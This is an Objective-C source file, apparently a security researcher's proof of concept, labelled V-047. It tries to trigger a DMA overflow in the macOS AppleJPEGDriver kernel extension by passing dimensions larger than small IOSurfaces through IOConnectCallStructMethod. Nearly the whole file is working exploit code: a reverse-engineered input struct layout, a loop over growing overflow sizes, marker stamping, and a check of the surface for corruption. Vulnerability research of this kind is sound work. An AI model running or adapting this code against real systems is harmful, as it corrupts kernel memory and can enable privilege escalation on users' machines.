/*
 * v047_dma_overflow.m — JPEG hardware DMA overflow via dimension mismatch
 *
 * Creates a small IOSurface, then tells the JPEG driver to encode at
 * larger dimensions than the surface can hold. The JPEG hardware DMA
 * writes past the surface buffer into adjacent kernel memory.
 *
 * From RE: the driver looks up the IOSurface by the ID at +0x30,
 * maps it via DART, then programs the hardware with dimensions from
 * +0x14 (width) and +0x18 (height). If dimensions > surface → DMA OOB.
 *
 * The key difference from previous attempts: we create a REAL IOSurface
 * with known small dimensions, pass its REAL ID at +0x30, but claim
 * LARGER dimensions at +0x14/+0x18.
 *
 * We also need the first IOSurface (output/dest) at offset +0x00/+0x04
 * which is the buffer ID used by setupBuffersForCoding_gated.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -O2 -fobjc-arc -o v047_dma_overflow v047_dma_overflow.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <mach/mach.h>

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

int main() {
    logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-dma-overflow.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 JPEG Hardware DMA Overflow ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* Step 1: Create a small source IOSurface (JPEG input) */
    logmsg("[Step 1] Creating IOSurfaces...\n");

    /* Small source surface — 16x16 BGRA = 1KB actual data */
    NSDictionary *smallProps = @{
        (id)kIOSurfaceWidth: @16,
        (id)kIOSurfaceHeight: @16,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    IOSurfaceRef srcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)smallProps);
    uint32_t srcID = IOSurfaceGetID(srcSurf);
    size_t srcAlloc = IOSurfaceGetAllocSize(srcSurf);
    logmsg("  Source: 16x16 BGRA, ID=%u, alloc=%zu\n", srcID, srcAlloc);

    /* Fill source with recognizable pattern */
    IOSurfaceLock(srcSurf, 0, NULL);
    void *srcBase = IOSurfaceGetBaseAddress(srcSurf);
    if (srcBase) memset(srcBase, 0x41, srcAlloc);
    IOSurfaceUnlock(srcSurf, 0, NULL);

    /* Destination surface — also small */
    IOSurfaceRef dstSurf = IOSurfaceCreate((__bridge CFDictionaryRef)smallProps);
    uint32_t dstID = IOSurfaceGetID(dstSurf);
    logmsg("  Dest:   16x16 BGRA, ID=%u, alloc=%zu\n",
           dstID, IOSurfaceGetAllocSize(dstSurf));

    /* Create Mach ports for both surfaces */
    mach_port_t srcPort = IOSurfaceCreateMachPort(srcSurf);
    mach_port_t dstPort = IOSurfaceCreateMachPort(dstSurf);
    logmsg("  Source port=0x%x, Dest port=0x%x\n", srcPort, dstPort);

    /* Step 2: Open AppleJPEGDriver */
    logmsg("\n[Step 2] Opening AppleJPEGDriver...\n");
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] not found\n"); return 1; }
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { logmsg("[FAIL] open: 0x%x\n", kr); return 1; }
    logmsg("[+] Opened\n");

    /* Step 3: Build input structs with dimension mismatch
     *
     * The struct layout (from RE):
     *   +0x00: source surface ID (uint32)
     *   +0x04: input buffer size (>= 0x100)
     *   +0x08: unknown
     *   +0x0C: output quality (>= 7)
     *   +0x14: width (attacker-controlled, LARGER than surface)
     *   +0x18: height (attacker-controlled, LARGER than surface)
     *   +0x1C: subsample mode
     *   +0x2C: chroma subsampling
     *   +0x30: dest surface ID or port (IOSurface mode flag)
     *   +0x38: source surface info
     *   +0x40: additional surface info
     *   +0x48: codec index
     */

    logmsg("\n[Step 3] Testing dimension mismatches...\n");

    uint8_t input[4096];
    uint8_t output[4096];

    struct {
        uint32_t width;
        uint32_t height;
        const char *desc;
    } dim_tests[] = {
        {16,   16,   "16x16 (match — no overflow)"},
        {32,   32,   "32x32 (2x surface — 3KB overflow)"},
        {64,   64,   "64x64 (4x surface — 15KB overflow)"},
        {128,  128,  "128x128 (8x — 63KB overflow)"},
        {256,  256,  "256x256 (16x — 255KB overflow)"},
        {16,   32,   "16x32 (1x2 — 1KB overflow)"},
        {32,   16,   "32x16 (2x1 — 1KB overflow)"},
        {17,   16,   "17x16 (+1 col — minimal overflow)"},
        {16,   17,   "16x17 (+1 row — minimal overflow)"},
    };
    int ntests = sizeof(dim_tests) / sizeof(dim_tests[0]);

    for (int t = 0; t < ntests; t++) {
        /* Try with IOSurface ID at +0x30 */
        memset(input, 0, sizeof(input));

        /* From RE: +0x00 = dest surface ID, +0x08 = source surface ID,
         * +0x30 = non-zero enables IOSurface mode (flag, not ID) */
        *(uint32_t *)(input + 0x00) = dstID;              /* DEST surface ID */
        *(uint32_t *)(input + 0x04) = 0x200;              /* input size */
        *(uint32_t *)(input + 0x08) = srcID;              /* SOURCE surface ID */
        *(uint32_t *)(input + 0x0c) = 0x10;               /* quality */
        *(uint32_t *)(input + 0x14) = dim_tests[t].width; /* LARGER width */
        *(uint32_t *)(input + 0x18) = dim_tests[t].height;/* LARGER height */
        *(uint32_t *)(input + 0x1c) = 0;                  /* subsample */
        *(uint32_t *)(input + 0x2c) = 0;                  /* chroma */
        *(uint64_t *)(input + 0x30) = 1;                  /* IOSurface mode ON */
        *(uint32_t *)(input + 0x48) = 0;                  /* codec */

        /* Stamp data region */
        for (int j = 0x84; j < 4096 - 7; j += 8)
            memcpy(input + j, "CORRUPT!", 8);

        {
            char line[256];
            int len = snprintf(line, sizeof(line),
                "test=%d dims=%s src=%u dst=%u\n",
                t, dim_tests[t].desc, srcID, dstID);
            if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
        }

        /* Try sel 5 (encoder) */
        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        logmsg("  [%d] sel5 %s → 0x%08x\n", t, dim_tests[t].desc, kr);

        /* Try sel 4 (decoder) */
        outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 4, input, sizeof(input),
                                       output, &outsz);

        if (t < 3 || kr != 0xe00002cc)
            logmsg("       sel4 → 0x%08x\n", kr);
    }

    /* Step 4: Try with Mach port instead of ID */
    logmsg("\n[Step 4] Trying with Mach ports...\n");

    for (int t = 0; t < 3; t++) {
        memset(input, 0, sizeof(input));
        *(uint32_t *)(input + 0x00) = dstID;
        *(uint32_t *)(input + 0x04) = 0x200;
        *(uint32_t *)(input + 0x08) = srcID;
        *(uint32_t *)(input + 0x0c) = 0x10;
        *(uint32_t *)(input + 0x14) = dim_tests[t].width;
        *(uint32_t *)(input + 0x18) = dim_tests[t].height;
        *(uint32_t *)(input + 0x1c) = 0;
        *(uint64_t *)(input + 0x30) = 1;         /* IOSurface mode */

        for (int j = 0x84; j < 4096 - 7; j += 8)
            memcpy(input + j, "CORRUPT!", 8);

        {
            char line[128];
            int len = snprintf(line, sizeof(line),
                "port test=%d dims=%s\n", t, dim_tests[t].desc);
            if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
        }

        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        logmsg("  port[%d] sel5 %s → 0x%08x\n", t, dim_tests[t].desc, kr);
    }

    /* Step 5: Check if destination surface was corrupted
     * If the DMA overflow happened, data past the 16x16 surface
     * would contain JPEG-encoded garbage */
    logmsg("\n[Step 5] Checking destination surface for corruption...\n");
    IOSurfaceLock(dstSurf, kIOSurfaceLockReadOnly, NULL);
    void *dstBase = IOSurfaceGetBaseAddress(dstSurf);
    if (dstBase) {
        uint8_t *bytes = (uint8_t *)dstBase;
        size_t dstAlloc = IOSurfaceGetAllocSize(dstSurf);
        int nonzero = 0;
        for (size_t i = 0; i < dstAlloc && i < 1024; i++) {
            if (bytes[i] != 0) nonzero++;
        }
        logmsg("  Dest surface: %d non-zero bytes in first 1KB\n", nonzero);
        if (nonzero > 0) {
            logmsg("  First 64 bytes: ");
            for (int i = 0; i < 64; i++) logmsg("%02x", bytes[i]);
            logmsg("\n");
        }
    }
    IOSurfaceUnlock(dstSurf, kIOSurfaceLockReadOnly, NULL);

    IOServiceClose(conn);
    CFRelease(srcSurf);
    CFRelease(dstSurf);
    close(logfd);
    logmsg("\n[*] Done.\n");
    return 0;
}
